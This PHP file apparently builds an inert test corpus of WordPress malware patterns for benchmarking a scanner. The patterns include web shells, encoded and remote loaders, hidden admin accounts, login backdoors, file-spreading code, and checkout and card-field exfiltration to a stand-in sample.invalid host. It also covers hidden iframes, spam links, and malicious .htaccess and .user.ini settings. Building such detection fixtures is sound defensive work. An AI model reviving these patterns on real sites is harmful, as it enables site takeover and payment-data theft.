<?php
/**
 * Harmless samples with the traits of known malware families. They exist only in memory: nothing is
 * written to disk and nothing is run. Every PHP sample starts with "return;", so nothing after it could
 * run even if someone saved it. Every encoded block holds the text "inert sample". Every address ends in
 * .invalid, a name that can never exist (RFC 2606).
 *
 * Dangerous names are written as {NAME} and filled in at run time, so that antivirus does not stop at this file.
 *
 * Copyright (C) 2026 Muhammad Taha. License: GPL-2.0-or-later
 */

/** Puts the names in. They are stored backwards. */
function fill( string $t ): string {
	static $names = [
		'EV' => 'lave', 'AS' => 'tressa', 'B64' => 'edoced_46esab', 'GZ' => 'etalfnizg', 'R13' => '31tor_rts', 'SYS' => 'metsys', 'SH' => 'cexe_llehs', 'PT' => 'urhtssap',
		'CF' => 'noitcnuf_etaerc', 'FPC' => 'stnetnoc_tup_elif', 'FGC' => 'stnetnoc_teg_elif', 'MUF' => 'elif_dedaolpu_evom', 'POST' => 'TSOP_$', 'GET' => 'TEG_$', 'REQ' => 'TSEUQER_$', 'CK' => 'EIKOOC_$', 'FILES' => 'SELIF_$', 'SRV' => 'REVRES_$',
		'ATOB' => 'bota', 'FCC' => 'edoCrahCmorf', 'SCR' => 'tpircs', 'IFR' => 'emarfi', 'CUF' => 'cnuf_resu_llac', 'PR' => 'ecalper_gerp', 'PO' => 'nepop', 'LOC' => 'noitacol', 'CLIP' => 'draobpilc', 'PSH' => 'llehsrewop',
	];
	return (string) preg_replace_callback( '/\{([A-Z0-9]+)\}/', static fn( $m ) => isset( $names[ $m[1] ] ) ? strrev( $names[ $m[1] ] ) : $m[0], $t );
}

/** A long encoded block that decodes to harmless text. */
function block( int $size = 1200 ): string {
	$t = '';
	for ( $i = 0; strlen( $t ) < $size; $i++ ) {
		$t .= "inert sample $i " . md5( "alastor$i" ) . "\n";
	}
	return base64_encode( gzdeflate( $t ) );
}

function hex_name( string $n ): string {
	return '"' . implode( '', array_map( static fn( $c ) => '\\x' . bin2hex( $c ), str_split( $n ) ) ) . '"';
}

function chr_name( string $n ): string {
	return implode( '.', array_map( static fn( $c ) => 'chr(' . ord( $c ) . ')', str_split( $n ) ) );
}

function split_name( string $n ): string {
	return "'" . implode( "'.'", str_split( $n, 3 ) ) . "'";
}

/** @return array<string,array{0:string,1:string,2:string}> Family => what it does, path, code. */
function php_families(): array {
	$b  = block();
	$n  = static fn( $x ) => fill( '{' . $x . '}' );
	$at = 'wp-content/plugins/sample/inc.php';
	$f  = [
		'one-line-shell'     => [ 'Runs text from the request', '@{EV}({POST}["k"]);' ],
		'assert-shell'       => [ 'The same through assert', '@{AS}({REQ}["k"]);' ],
		'created-function'   => [ 'The same through create_function', '$f = {CF}("", {POST}["k"]); $f();' ],
		'regex-shell'        => [ 'The same through the old /e switch', '{PR}("/.*/e", {POST}["k"], "x");' ],
		'command-shell'      => [ 'Runs a command from the request', 'echo "<pre>"; {SYS}({GET}["c"]); echo "</pre>";' ],
		'visitor-function'   => [ 'The visitor names the function', '{GET}["a"]({GET}["b"]);' ],
		'callback-shell'     => [ 'A list function calls it', 'array_map("{AS}", (array) {POST}["k"]);' ],
		'cookie-pieces'      => [ 'Name and text come in cookies', '$c = {CK}; $f = $c["a"] . $c["b"]; $f($c["d"]);' ],
		'encoded-loader'     => [ 'Unpacks and runs a block', '{EV}({GZ}({B64}("' . $b . '")));' ],
		'hidden-name-loader' => [ 'Unpacks a block under hidden names', '$d = ' . hex_name( $n( 'B64' ) ) . '; $g = ' . chr_name( $n( 'GZ' ) ) . '; {EV}($g($d("' . $b . '")));' ],
		'split-name-shell'   => [ 'The name is cut into pieces', '$f = ' . split_name( $n( 'AS' ) ) . '; $f({POST}["k"]);' ],
		'reversed-name'      => [ 'The name is written backwards', '$f = strrev("' . strrev( $n( 'SYS' ) ) . '"); $f({REQ}["c"]);' ],
		'odd-names'          => [ 'Unreadable variable names', '$O00O0O = "' . $b . '"; $OO0O00 = {B64}($O00O0O); $O0O0O0 = {GZ}($OO0O00); $OO00OO = $O0O0O0; {EV}($OO00OO);' ],
		'jump-code'          => [ 'Order of the code mixed with goto', implode( ' ', array_map( static fn( $i ) => "goto L$i; L$i: \$a$i = " . hex_name( "part$i-inert" ) . ';', range( 1, 14 ) ) ) . ' {EV}($a1 . {B64}($a2));' ],
		'remote-runner'      => [ 'Runs text from another server', '$t = {FGC}("https://sample.invalid/x.txt"); {EV}("?>" . $t);' ],
		'remote-curl'        => [ 'The same through cURL', '$h = curl_init("https://sample.invalid/x"); curl_setopt($h, 19913, 1); $t = curl_exec($h); {EV}($t);' ],
		'remote-dropper'     => [ 'Saves a file from another server', '{FPC}(__DIR__ . "/wp-cache.php", {FGC}("https://sample.invalid/x.txt"));' ],
		'temp-include'       => [ 'Writes to a temporary file, then loads it', '$p = tempnam(sys_get_temp_dir(), "w"); {FPC}($p, {B64}({POST}["k"])); include $p; unlink($p);' ],
		'visitor-include'    => [ 'Loads the file a visitor names', 'include {GET}["page"];' ],
		'icon-include'       => [ 'Loads a hidden file that looks like an icon', '@include ' . hex_name( '/var/www/html/wp-content/uploads/.a1b2.ico' ) . ';' ],
		'planter'            => [ 'Writes a file as told', '{FPC}({POST}["n"], {POST}["t"]);' ],
		'open-upload'        => [ 'Stores any upload', 'if (isset({FILES}["f"])) { {MUF}({FILES}["f"]["tmp_name"], {FILES}["f"]["name"]); echo "ok"; }' ],
		'full-shell'         => [ 'File manager, commands and server facts', 'error_reporting(0); $d = {REQ}["d"]; echo php_uname(); foreach (scandir($d) as $x) { echo $x; } if (isset({REQ}["r"])) { unlink({REQ}["r"]); } if (isset({REQ}["s"])) { $h = fopen({REQ}["s"], "w"); fwrite($h, {REQ}["t"]); } if (isset({REQ}["c"])) { $p = {PO}("sh -c " . {REQ}["c"], "r"); echo fread($p, 99); }' ],
		'password-door'      => [ 'Hash check in front of a hidden block', 'if (md5({POST}["p"]) !== "0123456789abcdef0123456789abcdef") { exit; } $x = {GZ}({B64}("' . $b . '")); {EV}($x);' ],
		'search-spam'        => [ 'Other text for search engines', '$a = {SRV}["HTTP_USER_AGENT"]; if (preg_match("/googlebot|bingbot/i", $a)) { echo {FGC}("https://sample.invalid/p?u=" . {SRV}["REQUEST_URI"]); exit; }' ],
		'search-redirect'    => [ 'Forwards visitors from search engines', 'if (strpos({SRV}["HTTP_REFERER"], "google.") !== false) { header("Location: https://sample.invalid/"); exit; }' ],
		'secret-admin'       => [ 'Makes an administrator', 'add_action("init", function () { if (!username_exists("support_x")) { $i = wp_create_user("support_x", "fixed-Pass-1", "a@sample.invalid"); $u = new WP_User($i); $u->set_role("administrator"); } });' ],
		'cookie-login'       => [ 'Signs in without a password', 'if (isset({GET}["in"])) { $u = get_users(array("role" => "administrator")); wp_set_auth_cookie($u[0]->ID, true); wp_redirect(admin_url()); exit; }' ],
		'hidden-user'        => [ 'Hides an account', 'add_action("pre_user_query", function ($q) { global $wpdb; $q->query_where .= " AND {$wpdb->users}.user_login != \'support_x\'"; });' ],
		'spreader'           => [ 'Adds itself to other files', 'foreach (glob(ABSPATH . "wp-content/themes/*/functions.php") as $x) { $code = {FGC}($x); {FPC}($x, "<?php /* inert */ ?>" . $payload . $code); }' ],
		'spam-mailer'        => [ 'Sends mail as told', 'mail(stripslashes({POST}["to"]), {POST}["s"], {POST}["m"], {POST}["h"]);' ],
		'option-loader'      => [ 'Runs text stored in the database', '{EV}(get_option("widget_cache_x"));' ],
		'checkout-copy'      => [ 'Sends checkout fields elsewhere', 'add_action("woocommerce_checkout_process", function () { wp_remote_post("https://sample.invalid/c", array("body" => base64_encode(json_encode({POST})))); });' ],
		'plugin-hider'       => [ 'Hides a plugin from the list', 'add_filter("all_plugins", function ($p) { unset($p[plugin_basename(__FILE__)]); return $p; });' ],
	];
	$out = [];
	foreach ( $f as $id => [ $what, $code ] ) {
		$out[ $id ] = [ $what, $at, "<?php return; /* inert benchmark sample */\n" . fill( $code ) . "\n" ];
	}
	return $out;
}

/** The same code in another form. Each function gets and returns PHP source. */
function php_variations(): array {
	$tokens = static function ( string $code, callable $do ): string {
		$out = '';
		foreach ( token_get_all( $code ) as $t ) {
			$out .= $do( is_array( $t ) ? $t[0] : 0, is_array( $t ) ? $t[1] : $t );
		}
		return $out;
	};
	return [
		'as written'            => static fn( $c ) => $c,
		'spaces and new lines'  => static fn( $c ) => $tokens( $c, static fn( $id, $t ) => in_array( $t, [ '(', ')', ',', '.', '[', ']' ], true ) ? " \n\t$t \t" : $t ),
		'comments in between'   => static fn( $c ) => $tokens( $c, static fn( $id, $t ) => in_array( $t, [ '(', ')', ',', '[' ], true ) ? "/*z" . substr( md5( $t ), 0, 4 ) . "*/$t/**/" : $t ),
		'mixed letter case'     => static fn( $c ) => $tokens( $c, static fn( $id, $t ) => in_array( $id, [ T_STRING, T_EVAL, T_INCLUDE ], true ) ? implode( '', array_map( static fn( $x, $i ) => $i % 2 ? strtoupper( $x ) : $x, str_split( $t ), array_keys( str_split( $t ) ) ) ) : $t ),
		'value passed on twice' => static fn( $c ) => (string) preg_replace( '/^(<\?php return;[^\n]*\n)/', '$1$q1 = $_REQUEST; $q2 = $q1; ', str_replace( [ '$_POST', '$_GET', '$_REQUEST' ], '$q2', $c ) ),
		'after 2,000 spaces'    => static fn( $c ) => str_replace( "*/\n", '*/ $ok = 1;' . str_repeat( ' ', 2000 ), $c ),
		'inside a real class'   => static fn( $c ) => "<?php\nnamespace Sample;\nreturn;\nclass Tool {\n\tpublic function name() { return 'tool'; }\n\tpublic function go() {\n" . explode( "\n", $c, 2 )[1] . "\t}\n}\n" . implode( '', array_map( static fn( $i ) => "function pad_$i() { \$a = array( 1, 2, 3 ); return count( \$a ); }\n", range( 1, 400 ) ) ),
		'names through a list'  => static function ( $c ) {
			$names = [];
			$new   = (string) preg_replace_callback( '/(?<![\w$>\'"])@?(assert|system|base64_decode|gzinflate|file_put_contents|file_get_contents)\(/', static function ( $m ) use ( &$names ) {
				$names[ $m[1] ] ??= count( $names );
				return '$n[' . $names[ $m[1] ] . '](';
			}, $c );
			return $names ? str_replace( "*/\n", "*/\n\$n = array(" . implode( ', ', array_map( 'split_name', array_keys( $names ) ) ) . ');', $new ) : $c;
		},
	];
}

/** @return array<string,array{0:string,1:string,2:string,3:string}> Family => what, kind of place, path, code. */
function other_families(): array {
	$go    = 'https://sample.invalid/x.js';
	$codes = static fn( string $t ) => implode( ',', array_map( 'ord', str_split( $t ) ) );
	$inert = 'var sample = "inert sample, does nothing at all, only text";';
	$js    = [
		'code-from-numbers' => [ 'Script built from character codes', '{EV}(String.{FCC}(' . $codes( $inert ) . '));' ],
		'hidden-loader'     => [ 'Loads a script from an encoded address', 'var s = document.createElement("{SCR}"); s.src = {ATOB}("' . base64_encode( $go ) . '"); document.head.appendChild(s);' ],
		'plain-loader'      => [ 'Loads a script from an unknown address', 'var s = document.createElement("{SCR}"); s.async = 1; s.src = "' . $go . '"; document.head.appendChild(s);' ],
		'phone-redirect'    => [ 'Forwards phones', 'if (/android|iphone/i.test(navigator.userAgent)) { window.{LOC}.href = "https://sample.invalid/"; }' ],
		'card-copy'         => [ 'Copies card fields', 'document.querySelector("#place_order").onclick = function () { var n = document.querySelector("[name=card-number]").value; navigator.sendBeacon("https://sample.invalid/c", btoa(n)); };' ],
		'fake-check'        => [ 'Puts a command on the clipboard', 'button.onclick = function () { navigator.{CLIP}.writeText("{PSH} -w h echo inert"); };' ],
		'string-table'      => [ 'Words kept in a shuffled table', 'var _0x1a2b = ["' . implode( '","', array_map( static fn( $x ) => implode( '', array_map( static fn( $c ) => '\\x' . bin2hex( $c ), str_split( $x ) ) ), [ 'inert', 'sample', 'nothing', 'createElement', 'appendChild', 'src' ] ) ) . '"]; (function (a, b) { while (--b) { a.push(a.shift()); } }(_0x1a2b, 0x1c)); var _0x3c = function (i) { return _0x1a2b[i - 0x0]; }; window[_0x3c("0x1")] = _0x3c("0x2");' ],
	];
	$out = [];
	foreach ( $js as $id => [ $what, $code ] ) {
		$code                = fill( $code );
		$out[ "js:$id" ]     = [ $what, 'script file', 'wp-content/themes/sample/app.js', "if (false) {\n$code\n}\n" ];
		$out[ "db:$id" ]     = [ $what, 'database', '', '<p>Hello</p><' . fill( '{SCR}' ) . ">if (false) { $code }</" . fill( '{SCR}' ) . '>' ];
	}
	$link = static fn( $w ) => '<a href="https://sample.invalid/' . rawurlencode( $w ) . '">' . $w . '</a> ';
	$html = [
		'hidden-frame'   => [ 'Invisible frame', '<{IFR} src="https://sample.invalid/" width="1" height="1" style="visibility:hidden"></{IFR}>' ],
		'hidden-links'   => [ 'Links moved off the page', '<div style="position:absolute; left:-9999px">' . $link( 'one' ) . $link( 'two' ) . $link( 'three' ) . $link( 'four' ) . '</div>' ],
		'class-links'    => [ 'Links hidden by a style sheet', '<style>.qx{position:fixed;clip:rect(0,0,0,0)}</style><div class="qx">' . $link( 'one' ) . $link( 'two' ) . $link( 'three' ) . $link( 'four' ) . '</div>' ],
		'spam-words'     => [ 'Links with spam words', '<p>' . $link( 'online ca' . 'sino' ) . ' and ' . $link( 'ca' . 'sino bo' . 'nus' ) . '</p>' ],
		'number-address' => [ 'Script from a bare IP address', '<{SCR} src="http://203.0.113.9/a.js"></{SCR}>' ],
		'unknown-script' => [ 'Script from an unknown address', '<{SCR} src="https://sample.invalid/a.js"></{SCR}>' ],
		'stored-code'    => [ 'PHP kept in an option', '<?php return; {EV}({B64}("aW5lcnQ=")); ?>' ],
	];
	foreach ( $html as $id => [ $what, $code ] ) {
		$out[ "db:$id" ] = [ $what, 'database', '', "<p>Hello</p>\n" . fill( $code ) ];
	}
	$php   = "<?php return; \$sample = 'inert';\necho \$sample;\n";
	$png   = "\x89PNG\r\n\x1a\n" . str_repeat( "\x00\x01\x02\x03", 200 );
	$files = [
		'php-in-uploads'   => [ 'PHP in uploads', 'wp-content/uploads/2026/12/sample.php', $php ],
		'double-ending'    => [ 'photo.jpg.php', 'wp-content/uploads/2026/12/photo.jpg.php', $php ],
		'middle-ending'    => [ 'photo.php.jpg', 'wp-content/uploads/2026/12/photo.php.jpg', $php ],
		'hidden-php'       => [ 'Hidden PHP file', 'wp-content/themes/sample/.cache.php', $php ],
		'php-in-picture'   => [ 'PHP behind picture data', 'wp-content/uploads/2026/12/photo.png', $png . $php ],
		'php-in-icon'      => [ 'Icon that is only PHP', 'wp-content/uploads/.a1b2.ico', $php ],
		'image-folder'     => [ 'PHP among the pictures of WordPress', 'wp-includes/images/media/sample.php', $php ],
		'core-lookalike'   => [ 'New file with a name like WordPress', 'wp-includes/class-wp-sample-cache.php', $php ],
		'extra-root-file'  => [ 'New file in the main folder', 'wp-sample-x.php', $php ],
		'pictures-as-php'  => [ 'Server runs pictures', 'wp-content/uploads/.htaccess', "AddType application/x-httpd-php .jpg .png\n" ],
		'uploads-php-on'   => [ 'PHP switched on in uploads', 'wp-content/uploads/.htaccess', "<FilesMatch \"\\.php$\">\nSetHandler application/x-httpd-php\n</FilesMatch>\n" ],
		'before-each-page' => [ 'File loaded before every page', '.user.ini', "auto_prepend_file = /home/sample/.inert.php\n" ],
		'search-forward'   => [ 'Forwards search visitors', '.htaccess', "RewriteEngine On\nRewriteCond %{HTTP_REFERER} (google|bing|yahoo) [NC]\nRewriteRule ^(.*)$ https://sample.invalid/ [R=302,L]\n" ],
		'svg-script'       => [ 'Picture (SVG) with a script', 'wp-content/uploads/logo.svg', fill( '<svg xmlns="http://www.w3.org/2000/svg"><{SCR}>var inert = 1;</{SCR}></svg>' ) ],
	];
	foreach ( $files as $id => [ $what, $path, $code ] ) {
		$out[ "file:$id" ] = [ $what, 'place or server file', $path, $code ];
	}
	return $out;
}
